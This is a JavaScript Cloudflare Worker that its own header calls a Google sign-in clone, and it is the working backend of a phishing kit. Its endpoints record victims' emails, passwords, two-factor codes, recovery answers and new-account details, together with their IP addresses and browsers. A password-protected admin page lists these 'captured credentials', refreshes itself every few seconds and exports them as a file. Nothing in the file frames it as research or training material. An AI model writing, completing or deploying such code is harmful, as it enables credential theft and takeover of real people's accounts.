/**
 * Google sign-in clone - Cloudflare Worker
 * Serves the static UI from ASSETS, captures credentials to KV, Basic-Auth admin.
 *
 * Assets are fetched through a redirect-safe helper: with
 * html_handling=auto-trailing-slash the assets layer answers /index.html with a
 * 307 to /. Handing that 307 to the browser loops forever while
 * run_worker_first is on, so asset redirects are resolved internally instead.
 *
 * Captures are stored one KV key per record (prefix "cap:") so concurrent
 * submits cannot clobber each other via read-modify-write.
 */

const PREFIX = "cap:";
const LEGACY_KEY = "captures";
const MAX_CAPTURES = 400;
const MAX_ASSET_HOPS = 3;
const LIST_LIMIT = 1000;

function corsHeaders(origin) {
  return {
    "Access-Control-Allow-Origin": origin || "*",
    "Access-Control-Allow-Headers": "Content-Type, Authorization",
    "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  };
}

function json(data, status = 200, extra = {}) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json", ...extra },
  });
}

function text(body, status = 200, extra = {}) {
  return new Response(body, {
    status,
    headers: { "Content-Type": "text/plain; charset=utf-8", ...extra },
  });
}

function clientIp(request) {
  return (
    request.headers.get("CF-Connecting-IP") ||
    request.headers.get("X-Forwarded-For")?.split(",")[0]?.trim() ||
    "unknown"
  );
}

async function parsePayload(request) {
  const ct = request.headers.get("Content-Type") || "";
  let src = {};
  try {
    if (ct.includes("application/json")) {
      const data = await request.json();
      if (Array.isArray(data)) src = { items: data };
      else if (data && typeof data === "object") src = data;
    } else {
      const form = await request.formData();
      for (const [k, v] of form.entries()) src[k] = v;
    }
  } catch {
    /* empty or unparsable body */
  }
  const out = {};
  for (const [k, v] of Object.entries(src)) {
    if (v == null) continue;
    out[String(k)] = String(v).slice(0, 800);
  }
  return out;
}

/** Sortable, newest-first key: inverted timestamp + random suffix. */
function recordKey() {
  const inverted = String(9999999999999 - Date.now()).padStart(13, "0");
  return PREFIX + inverted + ":" + crypto.randomUUID().slice(0, 8);
}

async function loadCaptures(env, limit = MAX_CAPTURES) {
  const page = await env.CAPTURES.list({ prefix: PREFIX, limit });
  const keys = page.keys.map((k) => k.name);
  if (!keys.length) return [];
  const map = await env.CAPTURES.get(keys);
  const out = [];
  for (const key of keys) {
    const raw = map.get(key);
    if (!raw) continue;
    try {
      out.push(JSON.parse(raw));
    } catch {
      /* skip corrupt record */
    }
  }
  return out;
}

async function trimCaptures(env) {
  let cursor;
  let seen = 0;
  do {
    const page = await env.CAPTURES.list({ prefix: PREFIX, limit: LIST_LIMIT, cursor });
    const doomed = [];
    for (const key of page.keys) {
      seen += 1;
      if (seen > MAX_CAPTURES) doomed.push(key.name);
    }
    if (doomed.length) await env.CAPTURES.delete(doomed);
    cursor = page.list_complete ? undefined : page.cursor;
  } while (cursor);
}

async function clearCaptures(env) {
  let cursor;
  do {
    const page = await env.CAPTURES.list({ prefix: PREFIX, limit: LIST_LIMIT, cursor });
    const keys = page.keys.map((k) => k.name);
    if (keys.length) await env.CAPTURES.delete(keys);
    cursor = page.list_complete ? undefined : page.cursor;
  } while (cursor);
  await env.CAPTURES.delete(LEGACY_KEY);
}

/** One-time move of the old single-key array into per-record keys. */
async function migrateLegacy(env) {
  const raw = await env.CAPTURES.get(LEGACY_KEY);
  if (!raw) return;
  let records = [];
  try {
    records = JSON.parse(raw);
  } catch {
    records = [];
  }
  if (Array.isArray(records)) {
    for (const record of records.slice(0, MAX_CAPTURES)) {
      await env.CAPTURES.put(recordKey(), JSON.stringify(record));
    }
  }
  await env.CAPTURES.delete(LEGACY_KEY);
  await trimCaptures(env);
}

async function capture(env, request, kind, data) {
  const record = {
    time: new Date().toISOString().replace("T", " ").slice(0, 19),
    kind,
    ip: clientIp(request),
    ua: (request.headers.get("User-Agent") || "").slice(0, 300),
    data: Object.fromEntries(Object.entries(data).filter(([, v]) => v !== "")),
  };
  await env.CAPTURES.put(recordKey(), JSON.stringify(record));
  await trimCaptures(env);
  return record;
}

function timingSafeEqual(a, b) {
  const enc = new TextEncoder();
  const ba = enc.encode(String(a ?? ""));
  const bb = enc.encode(String(b ?? ""));
  const len = Math.max(ba.length, bb.length);
  let out = ba.length ^ bb.length;
  for (let i = 0; i < len; i++) out |= (ba[i] || 0) ^ (bb[i] || 0);
  return out === 0;
}

/** true = authorised, false = bad credentials, "missing-secret" = unset. */
function checkAuth(request, env) {
  const expectPass = env.ADMIN_PASS || "";
  if (!expectPass) return "missing-secret";
  const header = request.headers.get("Authorization") || "";
  if (!header.startsWith("Basic ")) return false;
  try {
    const decoded = atob(header.slice(6));
    const idx = decoded.indexOf(":");
    if (idx < 0) return false;
    const user = decoded.slice(0, idx);
    const pass = decoded.slice(idx + 1);
    const expectUser = env.ADMIN_USER || "admin";
    return timingSafeEqual(user, expectUser) && timingSafeEqual(pass, expectPass);
  } catch {
    return false;
  }
}

function unauthorized(reason) {
  const body =
    reason === "missing-secret"
      ? "ADMIN_PASS is not set. Run: npx wrangler secret put ADMIN_PASS"
      : "Authentication required";
  return text(body, 401, { "WWW-Authenticate": 'Basic realm="Admin"' });
}

function escapeHtml(s) {
  const amp = String.fromCharCode(38);
  return String(s)
    .replace(/&/g, amp + "amp;")
    .replace(/</g, amp + "lt;")
    .replace(/>/g, amp + "gt;")
    .replace(/"/g, amp + "quot;");
}

function renderAdmin(records) {
  let rows;
  if (!records.length) {
    rows =
      "<tr><td colspan='5' class='empty'>No captures yet - open the sign-in page and submit something.</td></tr>";
  } else {
    rows = records
      .map((r) => {
        const details =
          Object.entries(r.data || {})
            .filter(([, v]) => v != null && v !== "")
            .map(([k, v]) => "<b>" + escapeHtml(k) + "</b>: " + escapeHtml(String(v)))
            .join("<br>") || "<i>-</i>";
        return (
          "<tr>" +
          "<td class='mono'>" + escapeHtml(r.time) + "</td>" +
          "<td><span class='badge'>" + escapeHtml(r.kind) + "</span></td>" +
          "<td class='mono'>" + escapeHtml(r.ip) + "</td>" +
          "<td class='mono'>" + details + "</td>" +
          "<td class='mono ua'>" + escapeHtml(r.ua || "-") + "</td>" +
          "</tr>"
        );
      })
      .join("");
  }

  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<meta http-equiv="refresh" content="5" />
<title>Admin log - captured credentials</title>
<style>
  :root { color-scheme: dark; }
  * { box-sizing: border-box; }
  body {
    margin: 0; padding: 24px;
    background: #0e0e0f; color: #e3e3e3;
    font: 14px/1.5 ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
  }
  h1 { font-size: 18px; font-weight: 600; margin: 0 0 4px; }
  .meta { color: #9aa0a6; font-size: 12px; margin-bottom: 16px; }
  .bar { display: flex; gap: 10px; align-items: center; margin-bottom: 16px; flex-wrap: wrap; }
  button, a.btn {
    background: #1f1f20; color: #e3e3e3; border: 1px solid #444746;
    padding: 6px 14px; border-radius: 999px; font: inherit; font-size: 12px;
    cursor: pointer; text-decoration: none;
  }
  button:hover, a.btn:hover { border-color: #a8c7fa; color: #a8c7fa; }
  table { width: 100%; border-collapse: collapse; }
  th, td { text-align: left; padding: 8px 10px; border-bottom: 1px solid #2a2a2b; vertical-align: top; }
  th { font-size: 11px; text-transform: uppercase; letter-spacing: .06em; color: #9aa0a6; }
  .mono { font-family: inherit; word-break: break-word; }
  .ua { color: #8e918f; font-size: 11px; max-width: 260px; }
  .badge {
    display: inline-block; padding: 1px 8px; border-radius: 999px;
    background: #062e6f; color: #a8c7fa; font-size: 11px; white-space: nowrap;
  }
  .empty { color: #9aa0a6; text-align: center; padding: 32px 10px; }
  b { color: #a8c7fa; font-weight: 600; }
</style>
</head>
<body>
  <h1>Captured credentials</h1>
  <p class="meta">${records.length} record(s) in KV &middot; auto-refresh every 5s</p>
  <div class="bar">
    <form method="post" action="/admin/clear" style="margin:0;">
      <button type="submit">Clear list</button>
    </form>
    <a class="btn" href="/admin/export">Download JSONL</a>
    <a class="btn" href="/admin/api/logs">JSON API</a>
    <a class="btn" href="/">Open sign-in page</a>
  </div>
  <table>
    <thead>
      <tr><th>Time</th><th>Type</th><th>IP</th><th>Data</th><th>User agent</th></tr>
    </thead>
    <tbody>${rows}</tbody>
  </table>
</body>
</html>`;
}

const API_MAP = {
  "/api/email": (d) => ({ kind: "email", data: { email: d.email || "" } }),
  "/api/login": (d) => ({
    kind: "login",
    data: { email: d.email || "", password: d.password || "" },
  }),
  "/api/2sv": (d) => ({
    kind: "2fa",
    data: { email: d.email || "", code: d.code || "" },
  }),
  "/api/recovery-email": (d) => ({
    kind: "recovery-email",
    data: { value: d.value || "" },
  }),
  "/api/recovery-password": (d) => ({
    kind: "recovery-password",
    data: { email: d.email || "", last_password: d.last_password || "" },
  }),
  "/api/create": (d) => ({
    kind: "create-account",
    data: {
      account_type: d.account_type || "",
      first_name: d.first_name || "",
      last_name: d.last_name || "",
      birthday: d.birthday || "",
      gender: d.gender || "",
      gmail: d.gmail || "",
      password: d.password || "",
    },
  }),
  "/api/event": (d) => ({
    kind: "event",
    data: { event: d.event || "", email: d.email || "" },
  }),
};

/** Fetch a static asset, resolving asset-layer redirects internally. */
async function fetchAsset(env, request, targetUrl) {
  const method = request.method === "HEAD" ? "HEAD" : "GET";
  const go = (target) =>
    env.ASSETS.fetch(
      new Request(target.toString(), {
        method,
        headers: request.headers,
        redirect: "manual",
      })
    );

  let current = targetUrl;
  let res = await go(current);

  for (let hop = 0; hop < MAX_ASSET_HOPS; hop++) {
    if (res.status < 300 || res.status >= 400) return res;
    const location = res.headers.get("Location");
    if (!location) return res;
    const next = new URL(location, current);
    if (next.pathname === current.pathname && next.search === current.search) return res;
    current = next;
    res = await go(current);
  }
  return res;
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const origin = env.CORS_ORIGIN || "*";
    const cors = corsHeaders(origin);

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: cors });
    }

    if (path === "/healthz") {
      return json({ status: "ok" }, 200, cors);
    }

    if (path === "/favicon.ico") {
      return new Response(null, { status: 204, headers: cors });
    }

    if (request.method === "POST" && API_MAP[path]) {
      const payload = await parsePayload(request);
      const { kind, data } = API_MAP[path](payload);
      await migrateLegacy(env);
      await capture(env, request, kind, data);
      return json({ ok: true }, 200, cors);
    }

    if (path === "/admin" || path.startsWith("/admin/")) {
      const auth = checkAuth(request, env);
      if (auth !== true) return unauthorized(auth);

      if (path === "/admin" && request.method === "GET") {
        await migrateLegacy(env);
        const records = await loadCaptures(env);
        return new Response(renderAdmin(records), {
          status: 200,
          headers: {
            "Content-Type": "text/html; charset=utf-8",
            "Cache-Control": "no-store",
            ...cors,
          },
        });
      }

      if (path === "/admin/clear" && request.method === "POST") {
        await clearCaptures(env);
        return Response.redirect(new URL("/admin", url).toString(), 302);
      }

      if (path === "/admin/export" && request.method === "GET") {
        const records = await loadCaptures(env);
        if (!records.length) return text("no capture file yet", 404, cors);
        const body = records.map((r) => JSON.stringify(r)).join("\n") + "\n";
        return new Response(body, {
          status: 200,
          headers: {
            "Content-Type": "application/x-ndjson",
            "Content-Disposition": 'attachment; filename="captures.jsonl"',
            ...cors,
          },
        });
      }

      if (path === "/admin/api/logs" && request.method === "GET") {
        const records = await loadCaptures(env);
        return json({ records }, 200, { ...cors, "Cache-Control": "no-store" });
      }

      return text("Not found", 404, cors);
    }

    if (env.ASSETS) {
      let asset = await fetchAsset(env, request, url);

      // Fallback for configs where "/" is not mapped to index.html.
      if (asset.status === 404 && (path === "/" || path === "")) {
        asset = await fetchAsset(env, request, new URL("/index.html", url));
      }

      if (asset.status !== 404) {
        const headers = new Headers(asset.headers);
        for (const [k, v] of Object.entries(cors)) headers.set(k, v);
        headers.set("X-Content-Type-Options", "nosniff");
        const body = asset.status === 304 || asset.status === 204 ? null : asset.body;
        return new Response(body, { status: asset.status, headers });
      }
    }

    if (path === "/" || path === "") {
      return text("index missing - check public/index.html", 500, cors);
    }

    return text("Not found", 404, cors);
  },
};
